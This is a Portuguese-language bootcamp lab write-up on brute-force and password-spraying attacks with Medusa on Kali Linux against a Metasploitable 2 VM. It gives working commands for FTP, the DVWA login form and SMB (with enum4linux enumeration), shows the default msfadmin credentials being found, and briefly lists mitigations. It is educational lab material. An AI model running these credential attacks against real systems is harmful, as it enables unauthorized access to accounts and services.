# Simulação de Ataques de Força Bruta com Medusa e Kali Linux

Projeto prático desenvolvido para o desafio do **Bootcamp Santander - Cibersegurança do Zero à Prática (DIO)**, com o objetivo de simular ataques de força bruta e *password spraying* em ambiente controlado e propor medidas de mitigação.

> ⚠️ **Aviso:** Todos os testes foram realizados exclusivamente em ambiente local isolado com máquinas virtuais para fins educacionais.

---

## 🖥️ Ambiente de Laboratório

- **Virtualizador:** VirtualBox (Placa em modo Bridge)
- **Máquina Atacante:** Kali Linux
- **Máquina Alvo:** Metasploitable 2 (`192.168.1.20`)
---

## 🧪 Cenários Executados

### 1. Força Bruta no Serviço FTP (Porta 21)

Criação das *wordlists* de usuários e senhas:

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

Execução do Medusa contra o serviço FTP utilizando 6 *threads* (`-t 6`):

```bash
medusa -h 192.168.1.20 -U users.txt -P pass.txt -M ftp -t 6
```

Validação do acesso obtido via cliente FTP:

```bash
ftp 192.168.1.20
# Login: msfadmin
# Senha: msfadmin
```

- **Resultado observado:** Credencial válida encontrada pelo Medusa para o usuário `msfadmin` (`msfadmin`), com acesso ao serviço FTP validado com sucesso.
---

### 2. Automação em Formulário Web (DVWA)

1. Acesso à aplicação vulnerável em `http://192.168.1.20/dvwa/login.php`.
2. Abertura das ferramentas de desenvolvedor (`F12` -> aba **Network**).
3. Tentativa de login com dados inválidos para inspecionar a requisição `POST` e identificar os campos enviados (`username`, `password`, `Login`) e a mensagem de falha retornada pela página.

Execução do ataque automatizado com Medusa realizado com sucesso.

```bash
medusa -h 192.168.1.20 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```

> **Lógica de detecção:** quando a resposta HTTP não retorna a string definida em `FAIL`, o Medusa identifica a tentativa como bem-sucedida.

---

### 3. Enumeração e *Password Spraying* em SMB

Enumeração inicial do alvo para levantamento de usuários e compartilhamentos:

```bash
enum4linux -a 192.168.1.20 | tee enum4_output.txt
less -R enum4_output.txt
```

*(Observação: caso rode `less enum4_output.txt` sem `-R`, pressione `y` para confirmar a leitura e `q` para sair).*

Criação das listas para o ataque de *password spraying* (testando poucas senhas comuns contra vários usuários identificados):

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

Execução do Medusa no módulo `smbnt`:

```bash
medusa -h 192.168.1.20 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

Validação da listagem de compartilhamentos com `smbclient`:

```bash
smbclient -L //192.168.1.20 -U msfadmin
```

- **Resultado observado:**
  ```text
  2026-12-18 16:45:21 ACCOUNT FOUND: [smbnt] Host: 192.168.1.20 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
  ```
  Acesso validado com sucesso via `smbclient`.


---

## 🛡️ Medidas de Mitigação e Prevenção

- **Política de senhas:** As senhas devem conter letras, números e caracteres diferentes, evitando combinações padrão ou previsíveis, além de serem alteradas periodicamente.
- **Bloqueio e limitação de taxa (*Rate Limiting* / *Account Lockout*):** O cenário ideal é limitar ou bloquear temporariamente o IP de origem após várias tentativas falhas consecutivas, em vez de depender apenas do bloqueio da conta do login utilizado.


---

## 📚 Aprendizados

- A interface do virtualizador apresentado nas aulas está diferente das versões atuais (ex.: VMware/VirtualBox), exigindo adaptação das configurações no **Oracle VirtualBox** (modo Bridge, BIOS/PAE e perfis de SO) para rodar as VMs de ataque e alvo.
- Configurar o ambiente completo para rodar 100% demandou bastante tempo e depuração inicial, mas deixou o laboratório pronto para os próximos módulos práticos.